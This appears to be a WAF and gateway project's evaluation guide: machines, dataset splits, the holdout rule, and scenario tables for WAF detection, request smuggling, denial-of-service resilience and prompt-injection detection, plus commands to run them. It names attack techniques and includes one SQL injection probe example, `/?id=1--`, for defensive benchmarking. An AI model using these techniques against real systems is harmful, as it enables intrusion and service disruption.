# Evaluation: what WaFi is measured on, how, and the results

This document is for anyone who wants to know how WaFi (the gateway, its
WAF and its LLM API) is evaluated against other gateways and WAFs: which
scenarios are measured, on which machines and data, how to run them again,
and what the latest numbers are. It also records how the WAF's default
combination of rule sets was chosen, and how a change is checked against
the WAF's detection baseline.

Related documents:
- [benchmarks/proxy-results.md](proxy-results.md): the scorecards
  of the full evaluation runs (latest 2026-12-29) and why WaFi's numbers
  come out as they do;
- [benchmarks/proxy-cases.md](proxy-cases.md): the first proxy
  benchmark kit (one rig per engine), whose rigs and engine configurations
  this evaluation reuses;
- [benchmarks/waf-engine.md](waf-engine.md): the WAF engine alone
  against libmodsecurity and Coraza, on a quiet machine;
- [waf/semantic-engine.md](../waf/semantic-engine.md): the semantic engine
  itself, with its own evaluation history;
- [build-and-rigs.md](../development/build-and-rigs.md): the build VM and the rig pool in
  detail.

## Contents

1. [Terms](#terms)
2. [What the evaluation measures and why](#what-the-evaluation-measures-and-why)
3. [Where measurements run](#where-measurements-run)
4. [Evaluation data](#evaluation-data)
5. [Scenarios](#scenarios)
6. [Running it](#running-it)
7. [Semantic engine evaluation](#semantic-engine-evaluation)
8. [Combining the CRS and the semantic rules](#combining-the-crs-and-the-semantic-rules-2026-12-30)
9. [API security: what catches the API CVEs](#api-security-what-catches-the-api-cves-2026-12-30)
10. [The detection regression check](#the-detection-regression-check)
11. [Results](#results)
12. [History: superseded results](#history-superseded-results)
13. [Notes on the tools](#notes-on-the-tools)

## Terms

| Term | Meaning |
| --- | --- |
| WAF | Web application firewall: rules that inspect each request (and optionally response) and refuse attacks. WaFi's WAF engine is `wafi-modsec`, compatible with ModSecurity's rule language (SecLang). |
| CRS | The OWASP Core Rule Set, the standard ModSecurity rule set. WaFi ships CRS 4.32.0 (`third_party/coreruleset`). |
| Paranoia level (PL1–PL4) | How many of the CRS's rules run: PL1 (the default) runs the precise ones, PL4 every rule. |
| Anomaly score, threshold | CRS rules add to a per-request score (a critical rule adds 5) instead of blocking; the request is refused when the score reaches the threshold (5 by default, so one critical rule blocks). |
| Semantic rules | WaFi's own rules (`crates/wafi-core/waf/semantic.conf`) that parse a value in 13 attack languages (SQL, XSS, shell, path, ...) with the semantic engine, `wafi-semantic` (docs/waf/semantic-engine.md). A finding has a tier: Low, Medium or High. **M+** means Medium or High (what the shipped rules block), **H** High only. |
| SLO capacity | The highest request rate an engine sustains with its p99 latency under a target (10 ms plain, 50 ms with the WAF). |
| p50, p99 | The median and the 99th-percentile latency. |
| TPR, FPR | True-positive rate (attacks refused) and false-positive rate (legitimate requests refused). |
| Rig | Three Azure Spot VMs (client, proxy, backend) on which the engines are compared; see [Where measurements run](#where-measurements-run). |
| Engine | One gateway or WAF under test: WaFi, nginx (with ModSecurity v3 as its WAF), HAProxy, Envoy (with Coraza compiled to WebAssembly), Caddy (with Coraza). |

## What the evaluation measures and why

Benchmarks usually measure one thing on one easy request: the most
requests per second on a fixed GET, or a WAF's detection rate on a payload
list. Real deployments fail where those axes meet:
- a WAF that blocks everything also blocks customers;
- a proxy that is fast on 1 KiB stalls behind one large upload;
- a rate that looks fine at the median is useless at p99;
- a parser that disagrees with the backend lets attacks through without
  looking at them.

The evaluation therefore measures every engine on the same rigs, on six
axes (performance, WAF efficacy, protocol correctness, resilience,
operations, the LLM gateway), and a scorecard compares the engines on each
axis without folding them into one number. Its principles:

1. **SLO capacity, not saturation.** The headline throughput is the SLO
   capacity, found by a rate sweep with wrk2 (which corrects coordinated
   omission: a stalled request delays the ones behind it instead of hiding
   them). The full latency-against-load curve is kept.
2. **Realistic traffic.** Requests come from a model of production (the
   *production mix*, below): browser page loads, API calls, form posts and
   uploads; Pareto-distributed body sizes; real header sets with cookies;
   multilingual text; a few percent attacks; HTTP/1.1 and HTTP/2,
   keep-alive and new connections. Every engine receives the same seeded
   sequence.
3. **Security and speed measured together.** Every throughput figure for a
   WAF comes with its detection and false-positive figures at the same
   configuration.
4. **Hostile conditions are first-class.** Each attack is measured by what
   it does to legitimate users' SLO, and by its amplification: the
   defender's CPU seconds per attacker request or byte.
5. **Repeatable and honest.** Pinned tool versions; calibrated rigs, and
   one rig for close results; distribution builds stated (OpenSSL versions
   and so on); every number traceable to raw output; the scorecard also
   lists where WaFi does not lead.

## Where measurements run

Four kinds of machine take part. Timing is only compared between engines
measured on the same machine; counts (detections, false positives,
conformance cases) do not depend on the machine.

```mermaid
flowchart LR
  dev["Development machine<br/>scripts, reports under ~/wafi-work"]
  build["Build machine<br/>machine run --class build: builds, test gates, callgrind"]
  quiet["Quiet machine<br/>machine run --class quiet: engine microbenchmarks on one CPU"]
  subgraph rig["A rig: three Spot VMs on one subnet"]
    client["client D16s_v5<br/>wrk, wrk2, h2load, attack tools"]
    proxy["proxy D4s_v5, Xeon 8370C<br/>one engine at a time on :443"]
    backend["backend D8s_v5<br/>nginx fixed bodies, slow.go, echo servers"]
    client -->|"TLS 1.3"| proxy
    proxy -->|"keep-alive"| backend
  end
  dev -->|"machine run"| build
  build -->|"machine fetch: results"| dev
  dev -->|"machine run --class rig: all.sh, or parallel.sh's jobs"| rig
  dev -->|"machine run"| quiet
```

| Machine | What runs there | Scripts |
| --- | --- | --- |
| **Rig** (proxy D4ds_v5, client D16ds_v5, backend D8ds_v5; Ubuntu 24.04; the machine scheduler's `rig` class) | every scenario of this document that sends traffic: the engine under test on the proxy machine, the load and attack tools on the client, the upstream on the backend. A rig is created for a job and deleted after it; the job runs on the client and drives the three hosts over SSH. Every rig carries every engine, installed by the job. | `scripts/dev/machine run --class rig`, `scripts/perf/proxies/setup.sh` (install), `scripts/eval/*` (scenarios) |
| **Build machine** (half of a Spot D48ds_v5) | release builds of `wafi-gateway`, the test gates, callgrind instruction counts. Not used for timing comparisons between engines. | `scripts/dev/machine run --class build`, `scripts/perf/micro/cg.sh` |
| **Quiet machine** (a Spot VM of the CPU family under test) | engine microbenchmarks that need an idle machine and one pinned CPU, on several CPU families (docs/benchmarks/waf-engine.md). | `scripts/dev/machine run --class quiet --cpu <family>` |
| **Any machine, no rig** | the dataset evaluations of the semantic engine and the WAF combination, and the detection regression check: the WAF engine runs in-process over recorded requests, so the results are counts, not times. | `scripts/waf/regression.sh`, `semantic-eval.sh`, `combo.py`, `LOCAL=1 semantic-ab.sh` |

**Fairness between rigs.** Rigs of the same VM size differ by up to about
20% in throughput (Spot VMs share hosts). So:
- a scenario runs all its engines on one rig, and its table compares like
  with like;
- every rig first runs the same calibration (nginx, HTTP/1.1 keep-alive,
  GET /1k, 256 connections), so rigs can be compared;
- a surprising difference is confirmed by an A/B on one rig, alternating
  the two binaries, before anyone acts on it.

Details (VM names, costs, cron jobs, lessons): [build-and-rigs.md](../development/build-and-rigs.md).

## Evaluation data

### Two kinds of data

The WAF is evaluated on two kinds of data, kept apart on purpose:

- **External benchmark suites** (called Track A in wafi-datasets):
  BlazeHTTP, the CSIC 2010 HTTP dataset, HttpParamsDataset and the CVE
  proof-of-concept requests. They are replayed as they are through each
  engine (scenarios E7, E9, E10, E16) and are **never used to train or tune
  anything**: wafi-datasets removes any training record that matches them
  (by request hash or payload skeleton) before it exports training data.
- **wafi-datasets' split corpus** (Track B): requests from many public
  sources, normalised to one record format and split into train,
  validation and holdout sets. The semantic engine, the WAF combination and
  the API security engine are measured on these.

[wafi-datasets](https://github.com/huangyingting/wafi-datasets) is a
separate repository and the only data source for evaluation and testing
(decision of 2026-12-30, docs/development/decisions.md); no dataset is committed to
this repository. Its `wafi-ds` pipeline fetches every source (pinned by
SHA-256), normalises it to *Canonical HTTP v3* records (one JSON line per
request, compressed with zstd) and cuts the splits.

```mermaid
flowchart TD
  sources["Public sources<br/>fetched by wafi-ds, SHA-256 pinned"]
  sources --> trackA["External suites (Track A)<br/>BlazeHTTP, CSIC 2010, HttpParams, CVE PoCs"]
  sources --> canon["Canonical HTTP v3 records (Track B)"]
  canon --> split{"Split by group:<br/>site, day, CVE, payload skeleton, endpoint"}
  split --> train["train (about 70%)<br/>model training; diagnosing misses"]
  split --> val["val (about 10%)<br/>the baseline; threshold calibration"]
  split --> hold["locked_holdout (about 20%)<br/>a release's final numbers, once"]
  split --> temporal["eval_temporal<br/>CVEs from 2025 on, zero-shot"]
  split --> apisec["api_security<br/>API security CVEs"]
  trackA -->|"replayed through each engine"| bench["Scenarios E7, E9, E10, E16"]
  trackA -.->|"matches purged; never trained or tuned on"| train
```

The split is by *group*: all requests of one site, one day of a
production log, one CVE, one payload skeleton or one API endpoint land in
the same split, so no near-duplicate of a validation request is in
training. `wafi-ds verify` checks that no group, request hash or CVE
appears in two splits.

### Splits

The evaluation reads `$WAFI_DATASETS_DIR/02_splits/<split>/<slice>.jsonl.zst`,
where `WAFI_DATASETS_DIR` is the artifacts directory of a wafi-datasets
checkout or download. To fetch the published splits into a directory of
their own (each file is checked against its SHA-256 in the snapshot's
lock file):

```bash
git clone https://github.com/huangyingting/wafi-datasets && cd wafi-datasets
uv run wafi-ds --data-root ~/wafi-datasets-v2 pull-hf \
  --repo-id huangyingting/wafi-datasets --what splits
# The snapshot's name is in the lock file, which pull-hf leaves in the
# Hugging Face cache; keep a copy beside the splits:
mkdir -p ~/wafi-datasets-v2/manifests
cp ~/.cache/huggingface/hub/datasets--huangyingting--wafi-datasets/snapshots/*/manifests/latest.lock.json \
  ~/wafi-datasets-v2/manifests/
export WAFI_DATASETS_DIR=~/wafi-datasets-v2
```

(wafi-datasets' `docs/WAFI_INTEGRATION.md` has the other commands.) If
the cache holds several snapshots, copy the lock file of the one just
pulled; its `snapshot_id` must match the splits' `manifest.json`
(`split_salt`, file checksums).

| Split | Use |
| --- | --- |
| `train` | model training (the prompt and attack classifiers); diagnosing misses (`--splits train`): any record may be looked at. Never a baseline. |
| `val` | the baseline every number in this document quotes, and threshold calibration. |
| `locked_holdout` | a release's final numbers, once, under the holdout rule below. |
| `eval_temporal` | CVEs newer than everything else (from 2025 on): zero-shot generalisation. From snapshot v2.0 it also holds benign requests (186 in v2.1, all `wafi_hard_benign`, below). |
| `api_security` | API security CVEs (BOLA/IDOR, broken access control, shadow endpoints, GraphQL), for `api_cve_eval`. |

Each split holds the same *slices*:

| Slice | Content |
| --- | --- |
| `attacks_in_scope` | attacks in the 13 languages the semantic engine parses. Each is graded `strong_construct` (it carries a complete construct of its language) or `minimal_probe` (a short probe such as `/?id=1--`, with label noise). |
| `attacks_out_of_scope` | attacks of other kinds |
| `benign_hard` | legitimate requests with attack-like syntax (developer content, SQL in prose, encoded values). From snapshot v2.0 each has a *subtype* (`benign_hard_subtype`), by where that syntax is: `api` (in the path, query or body of an API-shaped request: a JSON, XML or GraphQL body, an `/api/` path, an OAuth callback), `prose` (in the path, query or body of any other request: forms, search boxes, comments), `cookies` (only in cookies or forwarding headers). The files `benign_hard_api`, `benign_hard_cookies` and `benign_hard_prose` hold the same requests split by subtype. |
| `benign_full` | all legitimate requests (it contains `benign_hard`; its other requests have the subtype `none`) |

Snapshot v2.1 has three sources snapshot v1.0 did not have, two of them
generated by wafi-datasets itself:
- `wafi_hard_benign`: 2,790 legitimate requests written to be hard for a
  WAF: developer SQL, HTML, Jinja, Python and TypeScript snippets, attack
  syntax quoted in support tickets and documentation, encoded values
  (URL, Base64, hex, JSON `\u00XX`), modern API payloads and cookies;
- `wafi_evasion_synth`: synthetic attacks in several request locations and
  encodings, for the rarer languages (XPath, LDAP, NoSQL, XML,
  deserialisation, lookup, template, code);
- `nuclei_vulns`: Nuclei's proof-of-concept templates of vulnerabilities
  without a CVE id, beside its CVE templates (`nuclei_cves`).

### Holdout rule

1. `train` is for model training and for diagnosing misses. `val` gives the
   baseline and calibrates thresholds. Neither is a release's final number.
2. `locked_holdout` gives a release's final numbers, once, after tuning has
   stopped. **For a release** the release workflow does it
   (`.github/workflows/release.yml`, [releases.md](../development/releases.md#what-the-release-workflow-does)):
   once, on the commit being released, after the gate and the package
   passed, `scripts/waf/regression.sh --fetch --totals locked_holdout`
   measures the gateway's default WAF on the split's `attacks_in_scope`,
   `benign_hard` and `benign_full` slices and prints totals only
   (requests, refused, rate); the per-request results are deleted on the
   runner. The totals are published in the release's notes, which are the
   record of that use: a release needs no line in the log below. **Any
   other use** (for example the semantic engine's own numbers for a
   report: `scripts/waf/semantic-eval.sh --holdout "<release and why>"`,
   from a clean, committed tree) appends its date, commit, user and reason
   to [`docs/benchmarks/locked-holdout-uses.log`](locked-holdout-uses.log),
   in this repository rather than beside the data (which exists in one
   copy per machine); commit those lines with the numbers they produced.
   Neither keeps sample records, only counts.
3. Nobody looks at `locked_holdout` records, misses or false positives, and
   no change is made because of a `locked_holdout` result. If one is (a
   regression seen there and fixed), that holdout is spent.
4. A holdout serves one release report. After that, and once it is spent,
   its numbers are labelled "seen holdout", and wafi-datasets cuts a new
   one: a new *split salt* (the seed that assigns groups to splits) in its
   `manifests/holdout_guard.json`, or data the engine has not been tuned on.

The rule was set on 2026-12-30 (docs/development/decisions.md): numbers on data a
model trains on, or that tuning looks at, flatter it.

The tools enforce it. Every example that reads the splits (`waf_verdicts`,
`api_cve_eval`, `semantic_eval`, `combo_dump`, `crs_vs_semantic`,
`semantic_profile`, `semantic_spec_parity`) stops with exit status 2 on a
file under a `locked_holdout` directory or named for a holdout, and on any
record whose `eval_split` is `locked_holdout`, so a file that mixes splits
cannot be measured by mistake either
(`crates/wafi-modsec/examples/common/holdout.rs`). Only the two commands
of rule 2 pass `--holdout` to lift that: `scripts/waf/regression.sh
--totals locked_holdout` and `scripts/waf/semantic-eval.sh --holdout`
(with `--holdout`, `semantic_eval` keeps no sample request and writes no
mutation set or value dump). `scripts/waf/semantic_ab.py` refuses the
holdout sets without its own `--holdout "<reason>"`, and
`scripts/waf/regression.py` refuses a measured line whose `eval_split` is
`locked_holdout` outside `--totals`.

### Snapshots and split salts

A wafi-datasets *snapshot* (for example `20261230_v1.0`) is one build of
all splits, named in its `02_splits/manifest.json` with the build date,
the split salt and a checksum. Numbers are only comparable between
snapshots with the same salt.

- Snapshots v1.0 to v1.2 used the salt `wafi-semantic-eval-v1`, which kept
  four sources (`openappsec_legit`, `wamm`, `modsec30d`, `waftester`) in
  the same holdout as the semantic engine's earlier Dev/Holdout split.
  That holdout had been reported for every engine version, so it was no
  longer blind.
- From snapshot v2.0 (2026-12-30) the salt is `wafi-split-v2`: every
  salted group was reassigned, so `locked_holdout` (and `val`) changed
  membership. `modsec30d` (split by date), `eval_temporal` and
  `api_security` (by year and bucket) did not move.

The current numbers below (the semantic engine's baseline, the
combination's default and the detection regression check) are on
snapshot `20261230_v2.1`. The first baseline and the combination study
were measured on `20261230_v1.0`, before the re-salt; those numbers are
kept, labelled, and are comparable only with other v1 numbers
([History](#semantic-engine-baseline-on-the-retired-v1-split-2026-12-30)).

### Other third-party data

The efficacy scenarios also use public tools and payload collections
(GoTestWAF, PayloadsAllTheThings, SecLists, nemesida waf-bypass, WAFFLED,
AutoSpear, WAF-A-MoLE, the prompt-injection sets of L3). Each script
fetches its data at run time, pinned by commit and SHA-256, into
`~/wafi-work/testdata/`; none of it is committed.

## Scenarios

Each scenario has a short ID made of a letter for its axis and a number:
**P** performance, **E** WAF efficacy, **C** protocol correctness, **R**
resilience, **O** operations, **L** LLM gateway. The script headers in
`scripts/eval/` cite these IDs. Unless noted, every scenario runs every
engine (or every engine with a WAF) on one rig. Scripts are in
`scripts/eval/` unless a path is given.

### Performance under realistic load

| ID | Scenario | Metric | Script |
| --- | --- | --- | --- |
| P1 | SLO capacity of the plain proxy: the production mix, rate sweep | max requests/s at p99 ≤ 10 ms; latency curve | `slo.sh` (HTTP/1.1), `h2mix.sh` + `h2stat.py` (HTTP/2: h2load at fixed rates, percentiles from its per-request log) |
| P2 | SLO capacity with the WAF (CRS at PL1 and PL2), same mix | max requests/s at p99 ≤ 50 ms; CPU µs per request | same as P1 |
| P3 | Head-of-line isolation: small requests at a fixed rate while 5% of the traffic is 64 KiB to 1 MiB bodies | p99 of the small requests, against P2 without large bodies | `hol.sh` |
| P4 | Connection churn: new TLS connections a second, and TLS 1.3 session resumption | handshakes/s, share resumed, proxy CPU per handshake | `resume.sh`, `connhold/` (`-churn full\|resume`: each client keeps its own tickets) |
| P5 | Many connections: 10k, 50k, 100k idle and active | memory per connection, accept latency | `conns.sh`, `connhold/` (half from the client, half from the backend machine: one address has about 64,000 ports) |
| P6 | Scale-up: one vCPU, one vCPU on each physical core, then every vCPU, from the proxy's topology | throughput per core, scaling efficiency over physical cores, hyperthreading gain reported apart | `scale.sh` |
| P7 | Efficiency and cost | requests per CPU-second and per GiB; US$ per billion requests at Azure Spot and list prices | `report.py` (prices the SLO capacity) |
| P8 | Large objects: 1 MiB to 1 GiB, both directions, through the WAF too | CPU per GB, time to first byte, memory | `scripts/perf/proxies/run.sh` (category `extreme`) |

**The production mix** (`mix.py`, checked by `mixcheck.py`): 60% browser
GET with query and cookies, 20% JSON API (about 0.5–8 KiB), 8% form POST,
5% multipart upload (Pareto, 64 KiB to 8 MiB), 5% static assets, 2%
attacks from the attack corpus. It is written once as a seeded request
file and replayed with wrk2 (HTTP/1.1) and h2load (HTTP/2), so every engine
sees the same sequence.

On P6: on a D4s_v5 (2 cores, 2 threads each) WaFi and nginx scale 0.95–0.98
over cores and gain 1.31× from hyperthreading (2026-12-28). A first version
of the script counted vCPUs 0–1, which share a core, as "2 cores" and read
hyperthreading's yield as poor scaling.

### WAF efficacy

| ID | Scenario | Metric | Script |
| --- | --- | --- | --- |
| E1 | The CRS regression corpus, strict (PL4, threshold 1) and default (PL1, threshold 5) | attacks reaching the backend; benign tests blocked | `scripts/perf/proxies/accuracy.sh` |
| E2 | GoTestWAF (Wallarm): its attack sets with encodings and placements, its true-negative set, and API styles (REST, GraphQL, gRPC, SOAP, XML-RPC) | GoTestWAF score; true-positive and true-negative rates per class | `gotestwaf.sh` |
| E3 | Real benign traffic: the production mix's legitimate requests, plus BlazeHTTP's 33,219 benign samples (E7) as the large corpus | false-positive rate per million requests | `verdicts.sh` |
| E4 | Detection against false positives: PL1 to PL4, thresholds 5 to 20 | ROC-style points: where each engine can be tuned | `paranoia.sh` |
| E5 | Evasion and parser discrepancy: the same payloads through multipart variants (boundaries, charsets, duplicate fields, quoted-printable), JSON variants (unicode escapes, duplicate keys, deep nesting, numbers as strings), encodings (double URL, overlong UTF-8, mixed case), parameter pollution, gzip and chunked bodies | detection rate per technique | `evasion.py`, `evasion.sh` |
| E6 | Body-size coverage: attacks placed 1 KiB, 64 KiB, 1 MiB and 8 MiB into a body | detected or not; what each engine's limits do (inspect, skip, reject) | `evasion.py`, `evasion.sh` |
| E7 | BlazeHTTP (Chaitin): 658 attacks and 33,219 benign requests recorded from real traffic, replayed raw | detection, false positives, accuracy, the rules behind false positives | `blazehttp.sh`, `blazehttp-eval.patch` |
| E9 | Third-party attack data: PayloadsAllTheThings and SecLists payloads (SQL, XSS, path traversal, command, template, XXE, NoSQL and LDAP injection) in a query argument, a form field, a JSON member and a header; the CSIC 2010 dataset's normal and anomalous requests | attacks stopped per class and position; normal requests blocked | `datasets.sh`, `attackset.py` |
| E10 | Request-level proof-of-concept requests (PoCs) of public, high-impact web CVEs (Log4Shell and its obfuscations, Spring4Shell, Spring Cloud Function and Gateway, Text4Shell, Confluence OGNL, Struts, ...) and benign look-alikes, each mapped to the Azure WAF rule that covers it | PoCs stopped; look-alikes blocked | `datasets.sh`, `attackset.py` |
| E11 | The CRS as shipped against the CRS as a typical API deployment tunes it (REST methods and API content types allowed), on E2 and E7 | detection and false positives, default against tuned | `tuned.sh` (makes the `-tuned` variants) |
| E12 | open-appsec's WAF Comparison Project (1,040,242 legitimate requests from 185 sites, 73,924 malicious payloads) | TPR, TNR, balanced accuracy as the project defines them | **deferred** (2026-12-28; no script). Its requests are in wafi-datasets as the sources `openappsec_legit` and `openappsec_malicious`, so the semantic evaluation covers them. |
| E13 | nemesida-waf/waf-bypass: its payload sets by category (SQLi, XSS, RCE, LFI, SSTI, NoSQL, LDAP, SSRF, API, GraphQL, ...) in each zone (URL, arguments, body, cookie, User-Agent, Referer, header), with its own false-positive set | false negatives and false positives per category and zone | `wafbypass.sh`, `wafbypass.py` |
| E14 | WAFFLED (arXiv 2503.10846): parsing-discrepancy requests (malformed or unusual JSON, multipart and XML) through each WAF to echo servers of real frameworks (Laravel, Spring Boot, Flask, FastAPI, Express, Gin, Node http/busboy) | requests a framework parsed with the attack payload in a field (a bypass), against no WAF | `waffled.sh`, `waffled.py` |
| E15 | Adversarial mutation of SQL injection: AutoSpear (semantic-tree mutation with Monte-Carlo search) and WAF-A-MoLE (guided mutation) against each engine's block/pass verdict, fixed query budget and seed | share of payloads with a bypass found; queries needed | `mutation.sh`, `mutation.py` |
| E16 | Further public HTTP attack datasets where their licence allows: HttpParamsDataset (MIT). FWAF has no licence; ECML/PKDD 2007 and CSIC 2012 none usable: left out. | attacks stopped, benign blocked | `datasets.sh` (set `httpparams`) |
| – | WAFs without the CRS (open-appsec, SafeLine CE) on E2, E5, E7, E9 and E10 | as each scenario | `all.sh comparators`, `scripts/perf/proxies/comparators.sh` |

There is no E8.

### Protocol correctness and smuggling

| ID | Scenario | Metric | Script |
| --- | --- | --- | --- |
| C1 | h2spec (HTTP/2, RFC 9113 and HPACK) | conformance cases failed | `h2spec.sh` |
| C2 | Request smuggling: CL.TE, TE.CL, TE.TE with obfuscated Transfer-Encoding; HTTP/2 and HTTP/3 downgrades to HTTP/1.1 (the same 19 probes over each: H2.CL/H3.CL, H2.TE/H3.TE, CR, LF and NUL in names, values and pseudo-fields, connection-specific fields, a Host other than :authority); CRLF injection. Probes against an echo backend that records the raw requests. | probes the proxy forwards ambiguously (should be 0) | `smuggle.py`, `smuggle.sh`, `recorder.py` |
| C3 | HTTP/1.1 edge cases: obs-fold, NUL and bare CR in headers, oversized header lines and counts, duplicate Host and Content-Length, absolute-form targets | rejected, normalised or passed; differences from RFC 9112 | same as C2 |
| C4 | TLS configuration (testssl.sh) | protocol and cipher grade, known vulnerabilities | `tls.sh` |
| C5 | WebSocket conformance: Autobahn\|Testsuite (fuzzingclient) through each proxy to a conforming echo server; WaFi also with every message inspected | cases OK, NON-STRICT, UNIMPLEMENTED, FAILED | `websocket.sh` |
| C6 | QUIC and HTTP/3 error handling: h3spec, on the engines that serve HTTP/3 | cases failed | `h3spec.sh` |
| C7 | HTTP Garden (arXiv 2405.17737): the Garden's mutations of well-formed HTTP/1.1 streams through each proxy, the forwarded bytes given to several origin servers | forwarded streams the origins disagree about, or all reject (should be 0), counted when they reproduce | `garden.sh`, `garden/` |
| C8 | defparam/smuggler, a public smuggling scanner, default and exhaustive Transfer-Encoding mutations | potential desyncs (checked by hand), mutations refused | `smuggler.sh` |

### Resilience

The probe is legitimate traffic at a fixed rate, judged against the SLO,
while the attack runs.

| ID | Attack | Metric | Script |
| --- | --- | --- | --- |
| R1 | HTTP flood and TLS handshake flood | legitimate SLO kept; amplification | `scripts/perf/proxies/attack.sh` |
| R2 | Slowloris, slow POST, slow read (a client that reads responses one byte at a time) | connections held; memory; legitimate SLO | `exhaust.sh` (slow read); `attack.sh` |
| R3 | HTTP/2: Rapid Reset, MadeYouReset, CONTINUATION, HPACK, PING and SETTINGS floods, zero-window stalls | same | `scripts/perf/proxies/attack.sh` |
| R4 | WAF CPU exhaustion: many-argument bodies, deep JSON, 10,000-part multipart, gzip bombs in request bodies, ReDoS candidates | CPU per attacker request; legitimate SLO | `exhaust.py`, `exhaust.sh` |
| R5 | Backend trouble: slow, flapping, 5xx-ing and black-holing upstreams | error rate and latency seen by clients; recovery time | `backend.sh`, `probe.py` (per-second timeline); `/flaky` and `/count` in `scripts/perf/proxies/slow.go` |
| R6 | slowhttptest's four attacks: slow headers, slow body, the many-ranges "Apache Killer" (CVE-2011-3192), slow read, 150 s each | legitimate SLO kept; time until the proxy closed every attack connection | `slowhttp.sh` |

### Operations

| ID | Scenario | Metric | Script |
| --- | --- | --- | --- |
| O1 | Configuration reload under load | failed requests; latency spike; the reload command's own time | `ops.sh` (Envoy and Caddy have no reload path in the bench setup) |
| O2 | Rule update under load (a rule added, the engine reloaded) | failed requests; seconds to take effect | `ruleupdate.sh` (WaFi and nginx) |
| O3 | Start-up: time to serve and memory, with and without the full CRS | seconds, MiB | `ops.sh`, `startpoll.py`: timed from the moment the engine starts (`/run/bench-proxy.started`) to the first answered `GET /1k` over TLS, polled every 5 ms on the proxy |
| O4 | Soak: one hour at 70% of SLO capacity | drift in p99, memory, open files | `soak.sh` (asked for by name: `all.sh soak`) |
| O5 | Release soak: 24 hours of the released binary, CRS and semantic rules blocking, while rules, policy, configuration and CRS change | every change takes effect; no crash, panic or 5xx; refusals and passes level around changes; memory flat; descriptors back to idle | `soak-day.py` (one machine; below) |

### LLM gateway (WaFi only)

The other engines have no LLM API, so these scenarios measure WaFi alone,
or WaFi against public classifiers.

| ID | Scenario | Metric | Script |
| --- | --- | --- | --- |
| L1 | Streamed completions through the gateway to a mock upstream (`wafi-mock-llm`) | added time to first token (TTFT), inter-token gap, streams per core | `llm.sh`, `llm.py` |
| L2 | The prompt-injection classifier (`wafi-classifier`) | p50 and p99 latency per prompt length, prompts/s per core; completions/s with the classifier on | `classifier.sh` (the `latency` example, then `llm.sh` with the classifier on) |
| L3 | Prompt-injection detection on public sets (deepset, jackhhao, xTRam1 safe-guard, rikka-snow multilingual, Lakera Gandalf, PINT's example file, garak's promptinject, dan and latentinjection prompts) through the gateway, with public classifiers run offline beside it | precision, recall, F1, false-positive rate per set | `guardsets.sh`, `guardsets.py`, `guardsets_prep.py` (sets: `scripts/test/testdata/fetch.sh guard`) |

### Engine variants

On the proxy machine, `bench-proxy <name>` stops every engine and starts
one. The scenarios use these names:

| Name | What it is |
| --- | --- |
| `wafi`, `nginx`, `haproxy`, `envoy`, `caddy` | the plain proxy |
| `<engine>-waf` | the engine's benchmark WAF: `scripts/perf/waf-engine/waf.conf.in` (ModSecurity's recommended request settings, then CRS 4.32 at PL1). Envoy's Coraza WebAssembly filter carries its own CRS 4.14 and Coraza's recommended configuration. |
| `<engine>-acc` | the CRS corpus variant (E1): blocking at PL4, the corpus's own settings, threshold 1 |
| `<engine>-pl4` | PL4 with the CRS's default threshold (5), as a deployment would run that level |
| `<engine>-rec` | the benchmark WAF plus ModSecurity's recommended request-body checks (rules 200002–200004). Since commit `a1acf47` `waf.conf.in` has them, so `-rec` matters only on rigs set up before (`make_rec_variants` in `scripts/eval/lib/env.sh`). |
| `<engine>-tuned`, `wafi-tunedv3` | the API tuning of E11; `wafi-tunedv3` adds `SecRequestBodyUnknownArgs Off` |
| `wafi-waf33`, `nginx-waf33` | the benchmark WAF with CRS 3.3.2 (the base of Azure's DRS 2.1) |
| `wafi-semantic`, `wafi-waf-semantic` | the semantic rules alone, and CRS with the semantic rules (`semantic-ab.sh`) |
| `<engine>-ws`, `wafi-wsi`, `wafi-wsil`, `wafi-wsid`, `wafi-wsib` | WebSocket (C5): plain proxying; WaFi with every message inspected by the WAF; the same with the WAF's body limits raised to 32 MiB; that in detect mode (verdicts logged, nothing refused); that with binary messages checked for limits only |
| `<engine>-h3` | HTTP/3 listeners (C2 over HTTP/3, C6) |
| `openappsec-waf`, `safeline-waf` | WAFs without the CRS, in Docker on the proxy machine (`comparators.sh`) |
| `appgw-waf` | Azure Application Gateway reached through an L4 passthrough (`scripts/waf/azure-appgw/`) |

How a variant is made differs by engine. nginx + ModSecurity and Caddy +
Coraza load one rule file, `waf.conf`, so their variants load a copy of it
with the setting inserted before the CRS (`waf-pl4.conf`,
`waf-tuned.conf`, ...). wafi-gateway builds its WAF itself from the CRS
directory and its own engine settings (`crates/wafi-core/waf/engine.conf`),
so its variants keep `wafi-waf.toml` and add the setting as a file in
`[waf] before_crs` (loaded after the engine settings and the CRS set-up,
before the CRS rules: `acc.conf`, `pl4.conf`, `paranoia-pl<N>.conf`,
`tuned.conf`, `tunedv3.conf`, `wsl.conf`) or, for the rule update (O2), in
`[waf] rules` (loaded last). The scripts that make variants check that
each one names its file, so a variant can no longer silently be the plain
`-waf` configuration under another name (on 2026-12-30 the smoke mode found
`wafi-pl<N>`, `wafi-tuned`, `wafi-upd` and `wafi-wsil` doing exactly that
after `wafi-waf.toml` moved to the `[waf] crs` keys).

## Running it

The scripts are in `scripts/eval/`. They run in a rig job, on the rig's
client (`scripts/dev/machine run --class rig`,
[machines.md](../development/machines.md)), and drive its proxy, client and
backend over SSH (`scripts/perf/proxies/hosts.sh`). A rig's first job
builds this tree's `wafi-gateway` and `wafi-mock-llm` and sets the rig up
(`setup.sh`; `WAFI_BIN` names another gateway binary in the tree). Results
go to `$OUT`, in a job `eval-results/<date>` under the tree (the job's
`--results`; `scripts/dev/machine fetch <job id>` brings them back), one
JSON-lines file per scenario. `parallel.sh` runs on the development
machine and starts the rig jobs itself.

```bash
R='scripts/dev/machine run --class rig --priority measure --results eval-results'
$R -- scripts/eval/all.sh                   # every scenario but the soak on one rig, then scorecard.md (about 3 hours)
$R -- scripts/eval/all.sh soak              # the one-hour soak, wafi and nginx (SOAK_ENGINES)
# O5, the release soak: a released version, its attestation checked first.
scripts/dev/machine submit --class soak --timeout 25h30m --results results -- \
  python3 -I scripts/eval/ops/soak-day.py run --version 0.2.0 --sha256 <the tarball's SHA-256>
scripts/dev/machine logs JOB > soak.log; python3 -I scripts/eval/ops/soak-day.py report soak.log   # at any time
$R -- scripts/eval/all.sh gotestwaf evasion # some scenarios
$R --env PLAIN="wafi nginx" --env WAF="wafi-waf nginx-waf" -- scripts/eval/all.sh slo   # some engines
$R --env SMOKE=1 -- scripts/eval/all.sh     # the smoke mode, below
scripts/dev/machine fetch <job id>          # the run's results, in ~/wafi-work/machines/<job id>/eval-results/
